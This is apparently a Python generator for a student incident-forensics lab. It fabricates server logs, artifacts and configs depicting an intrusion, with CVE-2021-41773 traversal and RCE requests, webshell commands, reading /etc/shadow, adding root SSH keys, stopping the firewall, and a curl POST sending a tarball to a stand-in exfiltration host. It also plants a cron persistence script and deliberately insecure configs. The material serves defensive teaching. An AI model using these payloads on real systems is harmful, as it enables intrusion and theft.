#!/usr/bin/env python3
"""Генератор учебного кейса для лабораторной «Журналирование и аудит».

Строит детерминированно (по идентификатору студента) копию журналов
расследуемого сервера так, как они выглядели бы на реальной машине:

    var/log/auth.log           — sshd, pam, sudo
    var/log/syslog             — systemd, cron, ядро
    var/log/apache2/access.log  — веб-доступ: разведка и эксплуатация CVE
    var/log/apache2/error.log   — ошибки Apache, включая версию и CGI
    var/log/audit/audit.log    — события auditd (USER_CMD / SYSCALL / EXECVE / PATH)
    opt/incident/ticket.md     — заявка на расследование
    opt/incident/artifacts/    — найденные на хосте артефакты
    tmp/cache/<имя>.sh         — скрипт закрепления, оставленный нападавшим

У каждого студента свой кейс: имя хоста, IP-адреса, время, служебное имя
администратора, токен выгрузки и имя файла закрепления выводятся из
идентификатора. Поэтому скриншоты одного студента нельзя выдать за свои.

Запуск:
    python3 gen_case.py --student-id "Ivanov_I_I" --out /opt/lab_case

В stdout печатается JSON с параметрами кейса — его сохраняет setup-скрипт
(преподавателю он нужен для сверки отчёта).
"""

import argparse
import hashlib
import json
import os
import random
import sys
from datetime import datetime, timedelta, timezone

MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun",
          "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def hexstr(rnd, n):
    return "".join(rnd.choice("0123456789abcdef") for _ in range(n))


def syslog_ts(dt):
    return "%s %2d %02d:%02d:%02d" % (
        MONTHS[dt.month - 1], dt.day, dt.hour, dt.minute, dt.second)


def epoch(dt):
    return int(dt.astimezone(timezone.utc).timestamp())


class Line:
    """Строка журнала с моментом времени — чтобы сортировать по-настоящему."""

    def __init__(self):
        self.items = []

    def add(self, dt, text):
        self.items.append((dt, text))

    def text(self):
        return "\n".join(t for _, t in sorted(self.items, key=lambda x: x[0])) + "\n"


class Audit:
    """auditd: последовательные serial и связки записей одного события."""

    def __init__(self, rnd):
        self.rnd = rnd
        self.serial = rnd.randint(3000, 9000)
        self.items = []

    def _emit(self, dt, records):
        self.serial += self.rnd.randint(1, 3)
        head = "%.3f:%d" % (epoch(dt) + self.rnd.random(), self.serial)
        for rtype, body in records:
            self.items.append((dt, "type=%s msg=audit(%s): %s" % (rtype, head, body)))

    def exec_event(self, dt, user, uid, ses, cwd, argv, key, pid, tty="pts/0"):
        paths = []
        for i, arg in enumerate(argv):
            fname = arg.split("/")[-1] if arg.startswith("/") else arg
            paths.append(("PATH",
                          'item=%d name="%s" inode=%d dev=fd:00 mode=0100755 '
                          'ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0 '
                          'cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0'
                          % (i, fname, self.rnd.randint(10000, 900000))))
        execve = "argc=%d " % len(argv) + " ".join(
            'a%d="%s"' % (i, a) for i, a in enumerate(argv))
        proctitle = (argv[0] + "\x00" + " ".join(argv[1:])).encode().hex().upper()
        self._emit(dt, [
            ("USER_CMD",
             "pid=%d uid=%d auid=%d ses=%d subj=unconfined msg='cwd=\"%s\" "
             "cmd=%s terminal=%s res=success' UID=\"%s\" AUID=\"%s\""
             % (pid, uid, uid, ses, cwd, " ".join(argv).encode().hex().upper(),
                tty, user, user)),
            ("SYSCALL",
             'arch=c000003e syscall=59 success=yes exit=0 a0=7ffd2c1e4a10 '
             'a1=7ffd2c1e6b20 a2=7ffd2c1e4c80 a3=0 items=%d ppid=%d pid=%d '
             'auid=%d uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 '
             'tty=%s ses=%d comm="sudo" exe="/usr/bin/sudo" subj=unconfined '
             'key="%s"' % (len(argv) + 1, pid - 1, pid, uid, tty, ses, key)),
            ("EXECVE", execve),
            ("CWD", 'cwd="%s"' % cwd),
            ("PROCTITLE", "proctitle=" + proctitle),
        ] + paths)

    def open_event(self, dt, user, uid, ses, path, comm, key, pid):
        self._emit(dt, [
            ("SYSCALL",
             'arch=c000003e syscall=%d success=yes exit=3 a0=3 a1=0 a2=1b6 a3=0 '
             'items=1 ppid=%d pid=%d auid=%d uid=0 gid=0 euid=0 suid=0 fsuid=0 '
             'egid=0 sgid=0 fsgid=0 tty=pts/0 ses=%d comm="%s" exe="/usr/bin/%s" '
             'subj=unconfined key="%s"'
             % (257 if "crontab" in path else 2, pid - 1, pid, uid, ses,
                comm, comm, key)),
            ("CWD", 'cwd="/home/%s"' % user),
            ("PATH",
             'item=0 name="%s" inode=%d dev=fd:00 mode=0100640 ouid=0 ogid=42 '
             'rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 '
             'cap_frootid=0' % (path, self.rnd.randint(100000, 900000))),
            ("PROCTITLE", "proctitle=" + (comm + "\x00" + path).encode().hex().upper()),
        ])

    def text(self):
        return "\n".join(t for _, t in sorted(self.items, key=lambda x: x[0])) + "\n"


def build(args):
    seed = hashlib.sha256(args.student_id.strip().lower().encode()).hexdigest()
    rnd = random.Random(int(seed[:16], 16))

    base = datetime.strptime(args.date, "%Y-%m-%d")
    d0, d1, d2 = base, base + timedelta(days=1), base + timedelta(days=2)

    def at(day, h, m, s=0):
        return day.replace(hour=h, minute=m, second=s)

    # ---- уникальные параметры кейса -------------------------------------
    host = "srv-" + hexstr(rnd, 4)
    admin = rnd.choice(["webadmin", "sysops", "devops"])
    admin_uid = rnd.choice([1002, 1003, 1004])
    atk = "185.220.%d.%d" % (rnd.randint(100, 160), rnd.randint(2, 250))
    atk_p = rnd.randint(44000, 52000)
    atk_p2 = rnd.randint(44000, 52000)
    backup_ip = "10.0.%d.%d" % (rnd.randint(0, 3), rnd.randint(10, 60))
    token = hexstr(rnd, 8)
    persist_name = "." + hexstr(rnd, 6) + ".sh"
    key_comment = "kali@k" + hexstr(rnd, 4)
    exfil_host = "cdn-" + hexstr(rnd, 4) + ".example.net"
    internal_ip = "10.0.%d.%d" % (rnd.randint(4, 8), rnd.randint(2, 40))
    # второй адрес — «фоновый» шум интернета: перебор без успеха
    noise_ip = "185.220.%d.%d" % (rnd.randint(161, 220), rnd.randint(2, 250))
    webshell = "up_" + hexstr(rnd, 6) + ".php"
    admin_pw = "Summer" + str(rnd.randint(2020, 2026)) + "!"
    session = rnd.randint(2, 9)

    t_scan = at(d0, rnd.randint(7, 8), rnd.randint(0, 59), rnd.randint(0, 59))
    t_brute = at(d1, 2, 11, rnd.randint(0, 20))
    t_login = t_brute + timedelta(minutes=8, seconds=rnd.randint(0, 40))
    t_shadow = t_login + timedelta(minutes=1, seconds=4)
    t_keys = t_login + timedelta(minutes=3, seconds=37)
    t_ufw = t_login + timedelta(minutes=4, seconds=2)
    t_out = t_login + timedelta(minutes=21, seconds=15)
    t_web = t_login - timedelta(minutes=38, seconds=rnd.randint(0, 40))
    t_login2 = at(d2, 3, 28, rnd.randint(5, 55))
    t_cron = t_login2 + timedelta(minutes=1, seconds=rnd.randint(5, 50))
    t_tar = t_login2 + timedelta(minutes=16, seconds=18)
    t_post = t_tar + timedelta(seconds=2)
    t_out2 = t_login2 + timedelta(minutes=24, seconds=31)

    audit = Audit(rnd)
    auth, sysl, apache, aerr = Line(), Line(), Line(), Line()

    # ------------------------------------------------------------- auth ---
    def cron_root(dt, cmd):
        pid = rnd.randint(800, 900)
        auth.add(dt, "%s %s CRON[%d]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"
                 % (syslog_ts(dt), host, pid))
        auth.add(dt, "%s %s CRON[%d]: (root) CMD (%s)" % (syslog_ts(dt), host, pid + 1, cmd))
        auth.add(dt + timedelta(seconds=2),
                 "%s %s CRON[%d]: pam_unix(cron:session): session closed for user root"
                 % (syslog_ts(dt + timedelta(seconds=2)), host, pid))

    def ssh_ok(dt, user, uid, ip, how="password"):
        pid = rnd.randint(2100, 2600)
        if how == "password":
            auth.add(dt, "%s %s sshd[%d]: Accepted password for %s from %s port %d ssh2"
                     % (syslog_ts(dt), host, pid, user, ip, atk_p2))
        else:
            auth.add(dt, "%s %s sshd[%d]: Accepted publickey for %s from %s port %d ssh2: "
                          "RSA SHA256:%s"
                     % (syslog_ts(dt), host, pid, user, ip, rnd.randint(50000, 60000),
                        hexstr(rnd, 40)))
        auth.add(dt, "%s %s sshd[%d]: pam_unix(sshd:session): session opened for user %s(uid=%d) by (uid=0)"
                 % (syslog_ts(dt), host, pid, user, uid))
        auth.add(dt, "%s %s systemd-logind[688]: New session %d of user %s."
                 % (syslog_ts(dt), host, session, user))
        return pid

    def ssh_close(dt, user, pid):
        auth.add(dt, "%s %s sshd[%d]: pam_unix(sshd:session): session closed for user %s"
                 % (syslog_ts(dt), host, pid, user))
        auth.add(dt + timedelta(seconds=3),
                 "%s %s systemd-logind[688]: Session %d logged out. Waiting for processes to exit."
                 % (syslog_ts(dt + timedelta(seconds=3)), host, session))

    def sudo(user, dt, cmd, tty="pts/0"):
        auth.add(dt, "%s %s sudo:     %s : TTY=%s ; PWD=/home/%s ; USER=root ; COMMAND=%s"
                 % (syslog_ts(dt), host, user, tty, user, cmd))
        auth.add(dt, "%s %s sudo: pam_unix(sudo:session): session opened for user root(uid=0) by %s(uid=%d)"
                 % (syslog_ts(dt), host, user, admin_uid))
        auth.add(dt + timedelta(seconds=4),
                 "%s %s sudo: pam_unix(sudo:session): session closed for user root"
                 % (syslog_ts(dt + timedelta(seconds=4)), host))

    cron_root(at(d0, 7, 45, 2), "/usr/local/bin/backup-db.sh")
    cron_root(at(d0, 9, 0, 1), "/usr/sbin/logrotate /etc/logrotate.conf")

    # штатный вход резервного копирования
    bak_pid = ssh_ok(at(d0, 8, 3, 12), "backup", 1001, backup_ip, "publickey")
    ssh_close(at(d0, 8, 7, 11), "backup", bak_pid)

    # первичное сканирование с того же адреса
    users = ["admin", "test", "oracle", "postgres", "jenkins", "git", "ftpuser"]
    for i, user in enumerate(users + ["root", "root"]):
        dt = t_scan + timedelta(seconds=i * 4, milliseconds=0)
        pid = 1140 + i
        if user != "root":
            auth.add(dt, "%s %s sshd[%d]: Invalid user %s from %s port %d"
                     % (syslog_ts(dt), host, pid, user, atk, atk_p + i))
            auth.add(dt, "%s %s sshd[%d]: Failed password for invalid user %s from %s port %d ssh2"
                     % (syslog_ts(dt), host, pid, user, atk, atk_p + i))
        else:
            auth.add(dt, "%s %s sshd[%d]: Failed password for root from %s port %d ssh2"
                     % (syslog_ts(dt), host, pid, atk, atk_p + i))
    auth.add(t_scan + timedelta(minutes=1, seconds=44),
             "%s %s sshd[1157]: error: maximum authentication attempts exceeded for root "
             "from %s port %d ssh2 [preauth]"
             % (syslog_ts(t_scan + timedelta(minutes=1, seconds=44)), host, atk, atk_p + 12))

    # фоновый шум: внутренний адрес «промахнулся» паролем
    for i in (0, 1):
        dt = at(d0, 8, 31, 40 + i * 12)
        auth.add(dt, "%s %s sshd[%d]: Failed password for invalid user root from %s port %d ssh2"
                 % (syslog_ts(dt), host, 1209 + i, internal_ip, 44210 + i * 8))

    # ---- фон: шумный перебор из интернета (к успеху не приводит) ----
    for i in range(12):
        dt = t_brute + timedelta(seconds=i * rnd.randint(7, 18))
        pid = 2200 + i
        decoy = rnd.choice(["docker", "ubuntu", "ftpuser"])
        auth.add(dt, "%s %s sshd[%d]: Invalid user %s from %s port %d"
                 % (syslog_ts(dt), host, pid, decoy, noise_ip, atk_p + i))
        auth.add(dt, "%s %s sshd[%d]: Failed password for invalid user %s from %s port %d ssh2"
                 % (syslog_ts(dt), host, pid, decoy, noise_ip, atk_p + i))

    # ---- инцидент: вход по паролю, добытому из веб-приложения ----
    inc_pid = ssh_ok(t_login, admin, admin_uid, atk)
    sudo(admin, t_shadow, "/usr/bin/cat /etc/shadow")
    sudo(admin, t_keys, "/usr/bin/tee -a /root/.ssh/authorized_keys")
    sudo(admin, t_ufw, "/usr/bin/systemctl stop ufw")
    ssh_close(t_out, admin, inc_pid)

    cron_root(at(d1, 3, 0, 1), "/usr/sbin/logrotate /etc/logrotate.conf")
    bak2 = ssh_ok(at(d1, 9, 12, 44), "backup", 1001, backup_ip, "publickey")
    ssh_close(at(d1, 9, 15, 31), "backup", bak2)

    # ---- второе посещение: закрепление и выгрузка ----
    cron_root(at(d2, 3, 0, 1), "/usr/sbin/logrotate /etc/logrotate.conf")
    inc_pid2 = ssh_ok(t_login2, admin, admin_uid, atk)
    sudo(admin, t_cron, "/usr/bin/crontab -u www-data -", "pts/1")
    sudo(admin, t_tar, "/bin/tar czf /tmp/%s.tgz /var/www" % token, "pts/1")
    sudo(admin, t_post, "/usr/bin/curl -s -X POST --data-binary @/tmp/%s.tgz "
                        "http://%s/u/%s" % (token, exfil_host, token), "pts/1")
    ssh_close(t_out2, admin, inc_pid2)

    # ----------------------------------------------------------- syslog ---
    sysl.add(at(d0, 6, 12, 3), "%s %s systemd[1]: Started Daily apt download activities."
             % (syslog_ts(at(d0, 6, 12, 3)), host))
    sysl.add(at(d0, 6, 13, 11), "%s %s systemd[1]: apt-daily.service: Succeeded."
             % (syslog_ts(at(d0, 6, 13, 11)), host))
    sysl.add(at(d0, 6, 40, 2),
             "%s %s kernel: [   12.441020] audit: type=1400 audit(%.3f:28): "
             "apparmor=\"STATUS\" operation=\"profile_load\" profile=\"unconfined\" "
             "name=\"lsb_release\" pid=431 comm=\"apparmor_parser\""
             % (syslog_ts(at(d0, 6, 40, 2)), host, epoch(at(d0, 6, 40, 2))))
    sysl.add(at(d0, 6, 41, 9), "%s %s systemd[1]: Started The Apache HTTP Server."
             % (syslog_ts(at(d0, 6, 41, 9)), host))

    # закрепление: cron пользователя www-data
    t = t_cron + timedelta(minutes=5)
    for n in range(8):
        if t > t_out2 + timedelta(minutes=30):
            break
        sysl.add(t, "%s %s CRON[%d]: (www-data) CMD (/tmp/.cache/%s)"
                 % (syslog_ts(t), host, 4000 + n, persist_name))
        t += timedelta(minutes=5)

    sysl.add(t_ufw + timedelta(seconds=1),
             "%s %s systemd[1]: Stopping Uncomplicated firewall..."
             % (syslog_ts(t_ufw + timedelta(seconds=1)), host))
    sysl.add(t_ufw + timedelta(seconds=1),
             "%s %s systemd[1]: ufw.service: Deactivated successfully."
             % (syslog_ts(t_ufw + timedelta(seconds=1)), host))
    sysl.add(t_ufw + timedelta(seconds=1),
             "%s %s systemd[1]: Stopped Uncomplicated firewall."
             % (syslog_ts(t_ufw + timedelta(seconds=1)), host))

    # --------------------------------------------------- apache access ----
    # Web-вектор: Apache 2.4.49 собран из исходников и не обновлялся.
    # Уязвимость CVE-2021-41773: обход каталога через ".%2e", а при
    # включённом mod_cgi — выполнение команд через /bin/sh.
    def http(dt, ip, method, path, code, size,
             ua="Mozilla/5.0 (X11; Linux x86_64)", referer="-"):
        apache.add(dt, '%s - - [%s +0000] "%s %s HTTP/1.1" %d %d "%s" "%s"'
                   % (ip, dt.strftime("%d/%b/%Y:%H:%M:%S"), method, path,
                      code, size, referer, ua))

    def errlog(dt, level, msg):
        aerr.add(dt, "[%s] [%s] [pid %d] %s"
                 % (dt.strftime("%a %b %d %H:%M:%S.000000"), level,
                    rnd.randint(900, 1300), msg))

    # штатный трафик
    for h in (9, 12, 15, 18, 21):
        for _ in range(2):
            dt = at(d0, h, rnd.randint(0, 59), rnd.randint(0, 59))
            http(dt, "10.0.%d.%d" % (rnd.randint(0, 3), rnd.randint(2, 90)),
                 "GET", rnd.choice(["/", "/static/app.js", "/static/style.css"]),
                 200, rnd.randint(1800, 9000))
    for h in (5, 7, 20):
        for _ in range(2):
            dt = at(d1, h, rnd.randint(0, 59), rnd.randint(0, 59))
            http(dt, "10.0.%d.%d" % (rnd.randint(0, 3), rnd.randint(2, 90)),
                 "GET", rnd.choice(["/", "/static/app.js"]), 200, rnd.randint(1800, 9000))

    # запуск веб-сервера: видна версия (2.4.49 — уязвимая)
    errlog(at(d0, 6, 41, 9), "mpm_prefork:notice",
         "AH00163: Apache/2.4.49 (Unix) configured -- resuming normal operations")
    errlog(at(d0, 6, 41, 9), "core:notice", "AH00094: Command line: '/usr/local/apache2/bin/httpd'")

    # разведка
    for i, path in enumerate(["/admin/", "/.env", "/backup.zip", "/.git/config",
                              "/cgi-bin/", "/server-status"]):
        dt = t_web + timedelta(seconds=i * 11 + rnd.randint(0, 9))
        http(dt, atk, "GET", path, 404 if path != "/cgi-bin/" else 403, 199,
             "Mozilla/5.0 (compatible; Nmap Scripting Engine)")

    # CVE-2021-41773: обход каталога и чтение файлов
    t_cve1 = t_web + timedelta(minutes=2, seconds=rnd.randint(0, 30))
    http(t_cve1, atk, "GET",
         "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", 200, 1723)
    http(t_cve1 + timedelta(seconds=27), atk, "GET",
         "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/shadow", 403, 199)
    http(t_cve1 + timedelta(seconds=44), atk, "GET",
         "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/apache2/apache2.conf", 404, 199)

    # CVE-2021-41773: выполнение команд через /bin/sh
    t_rce = t_cve1 + timedelta(minutes=2, seconds=rnd.randint(0, 40))
    http(t_rce, atk, "POST",
         "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh", 200, 45, "curl/7.88.1")
    errlog(t_rce, "cgi:warn",
         "[client %s:%d] AH01220: Timeout waiting for output from CGI script "
         "/usr/local/apache2/cgi-bin/.%%2e/%%2e%%2e/%%2e%%2e/bin/sh"
         % (atk, rnd.randint(50000, 60000)))

    # веб-шелл и чтение .env с паролем администратора
    t_shell = t_rce + timedelta(minutes=1, seconds=rnd.randint(0, 50))
    http(t_shell, atk, "GET", "/uploads/%s?c=id" % webshell, 200, 41, "curl/7.88.1")
    http(t_shell + timedelta(seconds=63), atk, "GET",
         "/uploads/%s?c=cat%%20/var/www/.env" % webshell, 200, 268, "curl/7.88.1")
    http(t_shell + timedelta(seconds=95), atk, "GET",
         "/uploads/%s?c=cat%%20/etc/passwd" % webshell, 200, 1723, "curl/7.88.1")

    # ---------------------------------------------------------- audit -----
    cwd = "/home/" + admin
    audit.exec_event(t_shadow, admin, admin_uid, session, cwd,
                     ["/usr/bin/cat", "/etc/shadow"], "lab_cred_access", inc_pid)
    audit.open_event(t_shadow, admin, admin_uid, session, "/etc/shadow",
                     "cat", "lab_cred_access", inc_pid + 1)
    audit.exec_event(t_keys, admin, admin_uid, session, cwd,
                     ["/usr/bin/tee", "-a", "/root/.ssh/authorized_keys"],
                     "lab_persist", inc_pid)
    audit.exec_event(t_ufw, admin, admin_uid, session, cwd,
                     ["/usr/bin/systemctl", "stop", "ufw"], "lab_defense_off", inc_pid)
    audit.exec_event(t_cron, admin, admin_uid, session + 1, cwd,
                     ["/usr/bin/crontab", "-u", "www-data", "-"], "lab_persist", inc_pid2)
    audit.open_event(t_cron, admin, admin_uid, session + 1,
                     "/var/spool/cron/crontabs/www-data", "crontab",
                     "lab_persist", inc_pid2 + 1)
    # штатное событие для фона
    audit.exec_event(at(d0, 6, 43, 12), "deploy", 1001, 1, "/home/deploy",
                     ["/usr/bin/systemctl", "restart", "apache2"], "lab_sudo", 1088, "pts/2")

    # ------------------------------------------------------ файлы на диск --
    out = args.out
    files = {
        "auth": ("var/log/auth.log", auth.text()),
        "syslog": ("var/log/syslog", sysl.text()),
        "apache": ("var/log/apache2/access.log", apache.text()),
        "apache_err": ("var/log/apache2/error.log", aerr.text()),
        "audit": ("var/log/audit/audit.log", audit.text()),
    }
    for rel, content in files.values():
        p = os.path.join(out, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(content)

    inc = os.path.join(out, "opt/incident")
    os.makedirs(os.path.join(inc, "artifacts"), exist_ok=True)

    ticket = """# Заявка №{num}: подозрительная активность на сервере {host}

**Зарегистрирована:** {t0}
**Источник:** служба мониторинга — алерт «исходящий трафик выше нормы»
**Приоритет:** высокий

## Что известно

В ночь с {d1} на {d2} с сервера {host} ушло около 40 МБ исходящего трафика,
хотя ночью обновлений и бэкапов не было. Днём {d2} сайт отвечал медленно.

## Что нужно

По журналам восстановить: как злоумышленник попал на сервер, что делал,
что успел вынести и остались ли в системе следы закрепления.

Журналы — снятая копия с сервера, лежат в этом же каталоге в подпапке `var/log`.
Систему менять не нужно: задача — собрать факты, а не «починить» её.

## Что приложить к отчёту

- таймлайн «время — событие — источник журнала»;
- перечень индикаторов компрометации (адреса, имена, файлы, токены);
- рекомендации: что закрыть, чтобы это не повторилось.
""".format(num=rnd.randint(4000, 9000), host=host,
           d1=d1.strftime("%d.%m"), d2=d2.strftime("%d.%m"),
           t0=at(d2, 7, 12, 40).strftime("%d.%m.%Y %H:%M"))

    with open(os.path.join(inc, "ticket.md"), "w", encoding="utf-8") as fh:
        fh.write(ticket)

    sudoers = ("# Временное правило для автоматического деплоя (тикет {t})\n"
               "# TODO: сузить до конкретных команд и убрать беспарольный запуск\n"
               "{admin} ALL=(root) NOPASSWD: ALL\n"
               ).format(admin=admin, t=rnd.randint(3000, 3999))
    with open(os.path.join(inc, "artifacts/sudoers.d-deploy"), "w", encoding="utf-8") as fh:
        fh.write(sudoers)

    with open(os.path.join(inc, "artifacts/crontab-www-data"), "w", encoding="utf-8") as fh:
        fh.write("PATH=/usr/bin:/bin\n*/5 * * * * /tmp/.cache/{name}\n".format(name=persist_name))

    with open(os.path.join(inc, "artifacts/authorized_keys.added"), "w", encoding="utf-8") as fh:
        fh.write("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ%s %s\n"
                 % (hexstr(rnd, 60), key_comment))

    persist_dir = os.path.join(out, "tmp/cache")
    os.makedirs(persist_dir, exist_ok=True)
    persist_path = os.path.join(persist_dir, persist_name)
    with open(persist_path, "w", encoding="utf-8") as fh:
        fh.write("#!/bin/sh\n"
                 "# проверка связи с внешним узлом\n"
                 "T=%s\n"
                 "for u in http://%s/health http://%s/status; do\n"
                 "  curl -s -m 3 -o /dev/null \"$u?t=$T\" 2>/dev/null\n"
                 "done\n" % (token, exfil_host, exfil_host))
    os.chmod(persist_path, 0o755)

    # ---------------------------------------------- снимок конфигурации --
    # Реальный инцидент всегда заканчивается не только отчётом, но и
    # устранением. Чтобы можно было безопасно «потренироваться в починке»,
    # рядом с журналами лежит снимок конфигурации хоста.
    def put(rel, text, mode=0o644):
        p = os.path.join(out, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(text)
        os.chmod(p, mode)

    put("etc/ssh/sshd_config", """# Снимок конфигурации sshd с пострадавшего хоста {host}
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes
PermitEmptyPasswords no
UsePAM yes
MaxAuthTries 6
X11Forwarding no
Subsystem sftp /usr/lib/openssh/sftp-server
""".format(host=host))

    put("etc/sudoers.d/deploy", sudoers)

    put("etc/sudoers", """#
# This file MUST be edited with the 'visudo' command as root.
#
root    ALL=(ALL:ALL) ALL
%sudo   ALL=(ALL:ALL) ALL
#includedir /etc/sudoers.d
""")

    put("var/spool/cron/crontabs/www-data",
        "PATH=/usr/bin:/bin\n*/5 * * * * /tmp/.cache/{name}\n".format(name=persist_name), 0o600)

    put("root/.ssh/authorized_keys",
        "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ{orig} ops@bastion\n"
        "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ{added} {comment}\n"
        .format(orig=hexstr(rnd, 60), added=hexstr(rnd, 60), comment=key_comment), 0o600)

    put("etc/ufw/ufw.conf", """# /etc/ufw/ufw.conf
ENABLED=no
LOGLEVEL=low
IPV6=yes
""")

    put("usr/local/apache2/conf/httpd.conf", """# Apache 2.4.49, собран из исходников (не пакет Debian),
# поэтому обновления безопасности не приходили автоматически.
ServerRoot "/usr/local/apache2"
Listen 80
ServerName {host}
LoadModule mpm_prefork_module modules/mod_mpm_prefork.so
LoadModule authz_core_module modules/mod_authz_core.so
LoadModule cgid_module modules/mod_cgid.so
LoadModule dir_module modules/mod_dir.so
DocumentRoot "/var/www/html"
ErrorLog "logs/error_log"
CustomLog "logs/access_log" combined

# ВНИМАНИЕ: так делать нельзя — открывает доступ ко всей файловой системе
<Directory />
    AllowOverride None
    Require all granted
</Directory>

<Directory "/usr/local/apache2/cgi-bin">
    AllowOverride None
    Options +ExecCGI
    Require all granted
</Directory>

<Directory "/var/www/html">
    Options Indexes FollowSymLinks
    AllowOverride None
    Require all granted
</Directory>

<Files ".env">
    Require all denied
</Files>
""".format(host=host))

    put("opt/incident/artifacts/apache-version.txt",
        "$ /usr/local/apache2/bin/apachectl -v\n"
        "Server version: Apache/2.4.49 (Unix)\n"
        "Server built:   Sep 15 2021 12:04:31\n\n"
        "# установлен из исходников в /usr/local/apache2\n"
        "# пакетный apache2 (apt) не используется\n")

    put("opt/incident/artifacts/var-www-env.txt",
        "# файл /var/www/.env, прочитанный через веб-шелл\n"
        "APP_ENV=production\n"
        "DB_HOST=127.0.0.1\n"
        "DB_USER=app\n"
        "DB_PASS=Ch4ng3Me!\n"
        "ADMIN_USER={admin}\n"
        "ADMIN_PASS={pw}\n".format(admin=admin, pw=admin_pw))

    sha = hashlib.sha256(open(persist_path, "rb").read()).hexdigest()

    return {
        "student_id": args.student_id,
        "seed_sha256_16": seed[:16],
        "host": host,
        "admin_account": admin,
        "attacker_ip": atk,
        "case_token": token,
        "exfil_host": exfil_host,
        "incident_window": "%s .. %s" % (t_login.strftime("%Y-%m-%d %H:%M:%S"),
                                         t_out2.strftime("%Y-%m-%d %H:%M:%S")),
        "cve": "CVE-2021-41773 (Apache 2.4.49, path traversal -> RCE)",
        "webshell": "/uploads/" + webshell,
        "admin_password_leak": "/var/www/.env",
        "persist_path": "/tmp/.cache/" + persist_name,
        "persist_sha256": sha,
    }


def main(argv=None):
    ap = argparse.ArgumentParser(description="Генератор кейса «журналирование и аудит»")
    ap.add_argument("--student-id", required=True, help="например Ivanov_I_I")
    ap.add_argument("--out", required=True, help="каталог кейса")
    ap.add_argument("--date", default="2026-11-24",
                    help="первый день инцидента, ГГГГ-ММ-ДД (по умолчанию 2026-11-24)")
    args = ap.parse_args(argv)
    info = build(args)
    print(json.dumps(info, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
